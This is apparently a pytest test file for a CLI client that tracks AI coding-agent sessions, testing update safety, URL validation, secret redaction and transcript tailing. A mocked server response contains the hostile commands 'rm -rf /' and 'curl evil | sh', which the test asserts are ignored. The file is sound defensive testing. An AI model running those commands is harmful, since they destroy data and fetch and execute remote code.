"""Unit tests for promptyq_client CLI, hooks, secret redaction, projects, pq-run, and tailer."""
from __future__ import annotations

import base64
import io
import json
import stat
import struct
import sys
import zlib
from pathlib import Path
from typing import Any, Dict, List

import pytest

from promptyq_client import __version__
from promptyq_client import cli
from promptyq_client.pq_hooks import (
    install_hooks,
    is_safe_endpoint,
    process_hook_event,
    redact_payload,
    redact_sensitive_text,
)
from promptyq_client.pq_projects import (
    enable_project,
    is_project_enabled,
    list_tracked_projects,
    projects_registry_path,
    resolve_project_fast,
    touch_project_activity,
)
from promptyq_client.pq_run import (
    SpoolDB,
    distill_output,
    run_command_distilled,
    verify_receipt_signature,
)
from promptyq_client.pq_tailer import TailerOffsetDB, tail_once


def _make_tiny_png_b64(width: int = 12, height: int = 8) -> str:
    """Build a valid minimal PNG in memory using only stdlib zlib/struct."""
    sig = b"\x89PNG\r\n\x1a\n"

    def _chunk(ctype: bytes, data: bytes) -> bytes:
        crc = zlib.crc32(ctype + data) & 0xFFFFFFFF
        return struct.pack(">I", len(data)) + ctype + data + struct.pack(">I", crc)

    ihdr = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    raw_scanlines = b"".join(b"\x00" + b"\xff\x00\x00" * width for _ in range(height))
    idat = zlib.compress(raw_scanlines)
    png = sig + _chunk(b"IHDR", ihdr) + _chunk(b"IDAT", idat) + _chunk(b"IEND", b"")
    return base64.b64encode(png).decode("ascii")


@pytest.fixture()
def isolated_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    home = tmp_path / "home"
    pq_home = home / ".promptyq"
    home.mkdir(parents=True)
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("PROMPTYQ_HOME", str(pq_home))
    monkeypatch.delenv("PROMPTYQ_SERVER_URL", raising=False)
    monkeypatch.delenv("PROMPTYQ_ACCESS_TOKEN", raising=False)
    monkeypatch.delenv("PROMPTYQ_TRACK_ALL", raising=False)
    monkeypatch.setenv("NO_COLOR", "1")
    return home


# --------------------------------------------------------------------------------------
# 1. `pq enable --json`, `pq disable`, `pq projects` & `pq_projects` Registry
# --------------------------------------------------------------------------------------

def test_pq_enable_json_and_projects_registry(isolated_env: Path, tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    repo = tmp_path / "demo-repo"
    repo.mkdir()

    rc = cli.main(["enable", str(repo), "--home-dir", str(isolated_env), "--json"])
    assert rc == 0
    out = json.loads(capsys.readouterr().out)
    assert out["action"] == "enable"
    assert out["project"]["name"] == "demo-repo"
    assert out["project"]["enabled"] is True
    assert out["import_history"] is False

    reg_file = projects_registry_path(isolated_env)
    assert reg_file.is_file()
    assert stat.S_IMODE(reg_file.stat().st_mode) == 0o600

    pid = out["project"]["id"]
    assert is_project_enabled(pid, cwd=repo, home_dir=isolated_env) is True
    assert resolve_project_fast(repo, home_dir=isolated_env)["id"] == pid

    # Untracked sibling repo must remain disabled under opt-in-only mode
    other = tmp_path / "other-repo"
    other.mkdir()
    touch_project_activity("other12345678901", name="other-repo", path=str(other), agent="codex", home_dir=isolated_env)
    assert is_project_enabled("other12345678901", cwd=other, home_dir=isolated_env) is False

    listed = list_tracked_projects(isolated_env, only_enabled=True)
    assert [p["id"] for p in listed] == [pid]

    # Disable via CLI
    rc_dis = cli.main(["disable", str(repo), "--home-dir", str(isolated_env), "--json"])
    assert rc_dis == 0
    dis_out = json.loads(capsys.readouterr().out)
    assert dis_out["action"] == "disable"
    assert dis_out["project"]["enabled"] is False
    assert is_project_enabled(pid, cwd=repo, home_dir=isolated_env) is False


# --------------------------------------------------------------------------------------
# 2. `pq update --check` & Safe Local Update
# --------------------------------------------------------------------------------------

def test_pq_update_check_newer_same_and_unreachable(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    # Case A: Server advertises a newer version
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (
            200,
            {"latest_version": "3.9.0", "min_version": "3.1.0", "release_notes": "Bug fixes"},
            None,
        ),
    )
    rc = cli.main(["update", "--check", "--server", "https://promptyq.example.com", "--json"])
    assert rc == 0
    data = json.loads(capsys.readouterr().out)
    assert data["reachable"] is True
    assert data["current_version"] == __version__
    assert data["latest_version"] == "3.9.0"
    assert data["update_available"] is True
    assert data["upgrade_required"] is False

    # Case B: Server advertises same version
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (200, {"latest_version": __version__}, None),
    )
    rc = cli.main(["update", "--check", "--server", "https://promptyq.example.com", "--json"])
    assert rc == 0
    data = json.loads(capsys.readouterr().out)
    assert data["reachable"] is True
    assert data["update_available"] is False

    # Case C: Unreachable server
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (0, None, "connection refused"),
    )
    rc = cli.main(["update", "--check", "--server", "https://promptyq.example.com", "--json"])
    assert rc == 1
    data = json.loads(capsys.readouterr().out)
    assert data["reachable"] is False
    assert "connection refused" in data["error"]

    # Case D: Insecure remote plain HTTP URL refused before network
    rc = cli.main(["update", "--check", "--server", "http://promptyq.example.com", "--json"])
    assert rc == 1
    data = json.loads(capsys.readouterr().out)
    assert data["reachable"] is False
    assert "insecure" in (data["error"] or "").lower()


def test_pq_update_runs_only_safe_local_commands(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    app_dir = isolated_env / ".promptyq" / "app"
    (app_dir / ".git").mkdir(parents=True)
    (app_dir / "install.sh").write_text("#!/usr/bin/env bash\nexit 0\n", encoding="utf-8")

    # Even if a compromised server injects a malicious command field, pq update MUST ignore it.
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (
            200,
            {"latest_version": "9.9.9", "command": "rm -rf /", "install_cmd": "curl evil | sh"},
            None,
        ),
    )

    executed: List[List[str]] = []

    class _FakeProc:
        returncode = 0
        stdout = "Already up to date."
        stderr = ""

    def _fake_run(cmd, **kwargs):
        executed.append(list(cmd))
        return _FakeProc()

    monkeypatch.setattr(cli.subprocess, "run", _fake_run)

    rc = cli.main(["update", "--yes", "--server", "https://promptyq.example.com", "--dir", str(app_dir), "--json"])
    assert rc == 0
    out = json.loads(capsys.readouterr().out)
    assert out["updated"] is True
    assert executed == [
        ["git", "-C", str(app_dir), "pull", "--ff-only"],
        ["bash", str(app_dir / "install.sh"), "--no-launch", "--server", "https://promptyq.example.com"],
    ]

    # Also verify server_url saved in ~/.promptyq/config.json is preserved when --server is omitted
    executed.clear()
    assert cli.main(["config", "set-url", "https://saved.promptyq.example.com", "--json"]) == 0
    capsys.readouterr()
    rc2 = cli.main(["update", "--yes", "--dir", str(app_dir), "--json"])
    assert rc2 == 0
    capsys.readouterr()
    assert executed == [
        ["git", "-C", str(app_dir), "pull", "--ff-only"],
        ["bash", str(app_dir / "install.sh"), "--no-launch", "--server", "https://saved.promptyq.example.com"],
    ]


def test_release_url_validation_control_char_stripping_semver_and_set_url(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    default_rel = cli.DEFAULT_RELEASE_URL
    # Valid HTTPS release URL passes
    assert cli._validated_release_url("https://github.com/Fender2003/promptyq/releases/tag/v3.3.0") == (
        "https://github.com/Fender2003/promptyq/releases/tag/v3.3.0"
    )
    # Invalid / hostile URLs fall back cleanly
    for bad in (
        "http://github.com/Fender2003/promptyq/releases",
        "https://user:pass@github.com/Fender2003/promptyq/releases",
        "https://github.com/Fender2003/promptyq/releases with space",
        "https://github.com/Fender2003/promptyq/releases\x1b[31m",
        "https://github.com/Fender2003/promptyq/releases\x7f",
        "https://github.com/Fender2003/promptyq/" + ("a" * 600),
        "javascript:alert(1)",
        "",
        None,
    ):
        assert cli._validated_release_url(bad) == default_rel

    # Anchored semver parsing
    assert cli.parse_semver("3.2.0") == (3, 2, 0)
    assert cli.parse_semver("v3.2.1-rc.1+build.4") == (3, 2, 1)
    assert cli.parse_semver("3.2.0abc") is None
    assert cli.parse_semver("3.2") is None
    assert cli.parse_semver("abc") is None

    # Control characters stripped from release_notes before stdout output
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (
            200,
            {
                "latest_version": "3.4.0",
                "release_notes": "Fast fix\x1b[31m\x07\x7f!\nnext",
                "release_url": "https://user:pw@evil.example/x",
            },
            None,
        ),
    )
    rc = cli.main(["update", "--check", "--server", "https://promptyq.example.com"])
    assert rc == 0
    stdout = capsys.readouterr().out
    assert "\x1b" not in stdout
    assert "\x07" not in stdout
    assert "\x7f" not in stdout
    assert default_rel in stdout

    # `pq config set-url` validates and persists server_url
    rc_bad = cli.main(["config", "set-url", "http://insecure.example.com"])
    assert rc_bad == 2
    capsys.readouterr()

    rc_ok = cli.main(["config", "set-url", "https://team.promptyq.example.com/", "--json"])
    assert rc_ok == 0
    out_ok = json.loads(capsys.readouterr().out)
    assert out_ok["key"] == "server_url"
    assert out_ok["value"] == "https://team.promptyq.example.com"


# --------------------------------------------------------------------------------------
# 3. `pq_hooks` Secret Redaction, Pixel Stripping, Opt-In Gate & Failsafe CLI
# --------------------------------------------------------------------------------------

def test_pq_hooks_secret_redaction_and_pixel_stripping() -> None:
    sample_key = "sk-proj-abcdefghijklmnopqrstuvwxyz123456"
    sample_aws = "AKIAIOSFODNN7EXAMPLE"
    sample_gh = "ghp_1234567890abcdefghij1234567890abcd"
    sample_pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA12345\n-----END RSA PRIVATE KEY-----"
    text = (
        f"Authorization: Bearer super_secret_token_value_12345\n"
        f"OPENAI_API_KEY={sample_key}\n"
        f"AWS={sample_aws}\n"
        f"GH={sample_gh}\n"
        f"DB=postgres://admin:topsecretpass@db.example.com/app\n"
        f"{sample_pem}\n"
    )
    redacted = redact_sensitive_text(text)
    assert sample_key not in redacted
    assert sample_aws not in redacted
    assert sample_gh not in redacted
    assert "super_secret_token_value_12345" not in redacted
    assert "topsecretpass" not in redacted
    assert "MIIEpAIBAAKCAQEA12345" not in redacted
    assert "[REDACTED_PRIVATE_KEY]" in redacted

    png_b64 = _make_tiny_png_b64(width=16, height=10)
    payload = {
        "prompt": f"Fix bug with token={sample_key}",
        "content": [
            {
                "type": "image",
                "source": {"media_type": "image/png", "data": png_b64},
            }
        ],
    }
    clean = redact_payload(payload, context_text="traceback error screenshot")
    assert sample_key not in json.dumps(clean)
    assert png_b64 not in json.dumps(clean)
    img = clean["content"][0]
    assert img["type"] == "image_metadata"
    assert img["mime"] == "image/png"
    assert img["width"] == 16
    assert img["height"] == 10
    assert img["intent_hint"] == "error_screenshot"


def test_pq_hooks_opt_in_gate_auto_distill_and_endpoint_guard(isolated_env: Path, tmp_path: Path) -> None:
    assert is_safe_endpoint("https://promptyq.example.com") is True
    assert is_safe_endpoint("http://127.0.0.1:8765") is True
    assert is_safe_endpoint("http://localhost:8765") is True
    assert is_safe_endpoint("http://promptyq.example.com") is False

    repo = tmp_path / "hook-repo"
    repo.mkdir()
    spool = SpoolDB(tmp_path / "spool.sqlite3")

    # Initialize strict opt-in registry via enabling an unrelated repo first
    other = tmp_path / "other"
    other.mkdir()
    enable_project(other, home_dir=isolated_env)

    # Hook for untracked repo MUST be skipped with zero spool writes
    ev_skip, out_skip = process_hook_event(
        {"cwd": str(repo), "session_id": "s1", "prompt": "hello"},
        agent="claude",
        event_override="UserPromptSubmit",
        spool=spool,
        sync=False,
        home_dir=isolated_env,
    )
    assert ev_skip["skipped"] is True
    assert out_skip == {}
    assert spool.pending_event_count() == 0

    # Enable repo -> PreToolUse pytest should auto-wrap with pq-run and redact secrets
    enable_project(repo, home_dir=isolated_env)
    ev, harness_out = process_hook_event(
        {
            "cwd": str(repo),
            "session_id": "s1",
            "tool_name": "Bash",
            "tool_input": {"command": "pytest -q"},
            "tool_use_id": "tu-1",
        },
        agent="claude",
        event_override="PreToolUse",
        spool=spool,
        sync=False,
        home_dir=isolated_env,
    )
    assert ev["event_type"] == "tool_started"
    updated_cmd = harness_out["hookSpecificOutput"]["updatedInput"]["command"]
    assert " -- pytest -q" in updated_cmd
    assert spool.pending_event_count() == 1


def test_pq_hook_cli_failsafe_positional(isolated_env: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(sys, "stdin", io.StringIO("{not-valid-json"))
    assert cli.main(["hook", "claude", "PreToolUse"]) == 0


# --------------------------------------------------------------------------------------
# 4. `pq_run` Error-Preserving Distillation & Signed Bucket-A Receipts
# --------------------------------------------------------------------------------------

def test_pq_run_distillation_preserves_errors_exit_code_and_signature(isolated_env: Path, tmp_path: Path) -> None:
    noisy_pytest = "\n".join(
        [
            "============================= test session starts =============================",
            "platform linux -- Python 3.11.0",
            "collected 25 items",
            *[f"tests/test_ok.py::test_case_{i} PASSED" for i in range(24)],
            "tests/test_fail.py::test_boom FAILED",
            "================================== FAILURES ===================================",
            "__________________________________ test_boom __________________________________",
            "    def test_boom():",
            ">       assert 1 == 2",
            "E       assert 1 == 2",
            "tests/test_fail.py:12: AssertionError",
            "=========================== short test summary info ===========================",
            "FAILED tests/test_fail.py::test_boom - assert 1 == 2",
            "========================= 1 failed, 24 passed in 0.2s =========================",
        ]
    )
    distilled = distill_output(noisy_pytest, profile_name="pytest", exit_code=1, project_dir=tmp_path)
    assert "test_case_0 PASSED" not in distilled
    assert "tests/test_fail.py:12: AssertionError" in distilled
    assert "assert 1 == 2" in distilled
    assert "1 failed, 24 passed" in distilled

    # End-to-end execution via run_command_distilled preserves non-zero exit code & valid HMAC signature
    receipt = run_command_distilled(
        [sys.executable, "-c", "print('line1'); print('AssertionError: boom'); raise SystemExit(3)"],
        profile="generic",
        project_dir=tmp_path,
        spool_path=tmp_path / "spool.sqlite3",
        raw_log_dir=tmp_path / "raw_logs",
    )
    assert receipt.exit_code == 3
    assert receipt.signature_alg == "hmac-sha256"
    assert Path(receipt.raw_log_path).is_file()
    assert "AssertionError: boom" in receipt.distilled_output
    assert verify_receipt_signature(receipt.to_dict(), receipt.signature_alg, receipt.signature) is True


# --------------------------------------------------------------------------------------
# 5. `pq_tailer` Claude / Codex / Gemini Transcript Parsing
# --------------------------------------------------------------------------------------

def test_pq_tailer_parses_claude_codex_and_gemini(isolated_env: Path, tmp_path: Path) -> None:
    repo = tmp_path / "tailed-repo"
    repo.mkdir()
    enable_project(repo, home_dir=isolated_env)

    # 1) Claude Code JSONL transcript
    claude_root = tmp_path / "claude_projects" / "demo"
    claude_root.mkdir(parents=True)
    secret_tok = "sk-ant-api03-secretvalue1234567890abcdef"
    claude_records: List[Dict[str, Any]] = [
        {
            "type": "user",
            "sessionId": "claude-sess-1",
            "cwd": str(repo),
            "timestamp": "2026-12-21T10:00:00Z",
            "message": {"role": "user", "content": f"Please fix auth with key {secret_tok}"},
        },
        {
            "type": "assistant",
            "sessionId": "claude-sess-1",
            "cwd": str(repo),
            "timestamp": "2026-12-21T10:00:05Z",
            "message": {
                "id": "msg-c1",
                "model": "claude-sonnet-4-5",
                "usage": {"input_tokens": 100, "output_tokens": 40, "cache_read_input_tokens": 50},
                "content": [{"type": "text", "text": "Fixed auth cleanly."}],
            },
        },
    ]
    (claude_root / "session.jsonl").write_text(
        "\n".join(json.dumps(r) for r in claude_records) + "\n", encoding="utf-8"
    )

    # 2) Codex CLI rollout JSONL transcript
    codex_root = tmp_path / "codex_sessions" / "2026" / "12"
    codex_root.mkdir(parents=True)
    codex_records: List[Dict[str, Any]] = [
        {
            "type": "session_meta",
            "timestamp": "2026-12-21T10:01:00Z",
            "payload": {"id": "codex-sess-1", "cwd": str(repo)},
        },
        {
            "type": "event_msg",
            "timestamp": "2026-12-21T10:01:02Z",
            "payload": {"type": "user_message", "message": "Add unit tests for parser"},
        },
        {
            "type": "event_msg",
            "timestamp": "2026-12-21T10:01:08Z",
            "payload": {"type": "agent_message", "message": "Added unit tests."},
        },
    ]
    (codex_root / "rollout-2026-12-21.jsonl").write_text(
        "\n".join(json.dumps(r) for r in codex_records) + "\n", encoding="utf-8"
    )

    # 3) Gemini CLI session JSON transcript
    gemini_root = tmp_path / "gemini_tmp" / "projhash" / "chats"
    gemini_root.mkdir(parents=True)
    gemini_doc = {
        "sessionId": "gemini-sess-1",
        "cwd": str(repo),
        "messages": [
            {
                "id": "g1",
                "type": "user",
                "timestamp": "2026-12-21T10:02:00Z",
                "content": "Refactor database helper",
            },
            {
                "id": "g2",
                "type": "gemini",
                "timestamp": "2026-12-21T10:02:06Z",
                "model": "gemini-2.5-pro",
                "content": "Refactored helper safely.",
                "tokens": {"input": 80, "output": 30, "cached": 20},
            },
        ],
    }
    (gemini_root / "session-2026-12-21.json").write_text(json.dumps(gemini_doc), encoding="utf-8")

    spool = SpoolDB(tmp_path / "tail_spool.sqlite3")
    offsets = TailerOffsetDB(tmp_path / "tail_offsets.sqlite3")

    stats = tail_once(
        claude_dir=tmp_path / "claude_projects",
        codex_dir=tmp_path / "codex_sessions",
        gemini_dir=tmp_path / "gemini_tmp",
        spool=spool,
        offset_db=offsets,
        flush=False,
        only_enabled_projects=True,
        home_dir=isolated_env,
    )
    assert stats.files_scanned == 3
    assert stats.by_agent["claude"]["events_emitted"] >= 2
    assert stats.by_agent["codex"]["events_emitted"] >= 2
    assert stats.by_agent["gemini"]["events_emitted"] >= 2

    # Verify secret was redacted before entering SQLite spool
    events = spool.fetch_events(limit=100)
    assert secret_tok not in json.dumps(events)

    # Second sweep without file changes emits 0 new events
    stats2 = tail_once(
        claude_dir=tmp_path / "claude_projects",
        codex_dir=tmp_path / "codex_sessions",
        gemini_dir=tmp_path / "gemini_tmp",
        spool=spool,
        offset_db=offsets,
        flush=False,
        only_enabled_projects=True,
        home_dir=isolated_env,
    )
    assert stats2.events_emitted == 0


# --------------------------------------------------------------------------------------
# 6. CLI Smoke: `pq init`, `pq login`, `pq config`, `pq mini --no-open`, `pq doctor`
# --------------------------------------------------------------------------------------

def test_cli_init_login_config_mini_doctor(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    rc_init = cli.main(["init", "--server", "https://promptyq.example.com", "--home-dir", str(isolated_env), "--json"])
    assert rc_init == 0
    init_data = json.loads(capsys.readouterr().out)
    assert init_data["server_url"] == "https://promptyq.example.com"
    assert init_data["hooks"]["claude"]["status"] == "installed"
    assert init_data["hooks"]["codex"]["status"] == "installed"
    assert init_data["hooks"]["gemini"]["status"] == "installed"

    rc_login = cli.main(["login", "--server", "https://promptyq.example.com", "--token", "tok_test_1234567890", "--no-open", "--json"])
    assert rc_login == 0
    login_data = json.loads(capsys.readouterr().out)
    assert login_data["token_saved"] is True
    assert "tok_test_1234567890" not in json.dumps(login_data)
    cfg_file = Path(login_data["config_path"])
    assert stat.S_IMODE(cfg_file.stat().st_mode) == 0o600

    # `pq config show` masks token
    rc_cfg = cli.main(["config", "show", "--json"])
    assert rc_cfg == 0
    cfg_out = json.loads(capsys.readouterr().out)
    assert cfg_out["config"]["server_url"] == "https://promptyq.example.com"
    assert "tok_test_1234567890" not in json.dumps(cfg_out)

    # `pq mini --no-open`
    rc_mini = cli.main(["mini", "--no-open", "--json"])
    assert rc_mini == 0
    mini_out = json.loads(capsys.readouterr().out)
    assert mini_out["url"].startswith("https://promptyq.example.com/mini?project=")

    # `pq doctor --json` with mocked network
    monkeypatch.setattr(cli, "_http_get_json", lambda url, timeout=3.0, token=None: (200, {"ok": True, "latest_version": __version__}, None))
    rc_doc = cli.main(["doctor", "--home-dir", str(isolated_env), "--json"])
    assert rc_doc == 0
    doc_out = json.loads(capsys.readouterr().out)
    assert doc_out["all_ok"] is True

    # Cleanup hooks check via install_hooks idempotency
    res = install_hooks(["claude"], home_dir=isolated_env)
    assert res["claude"]["added"] == 0
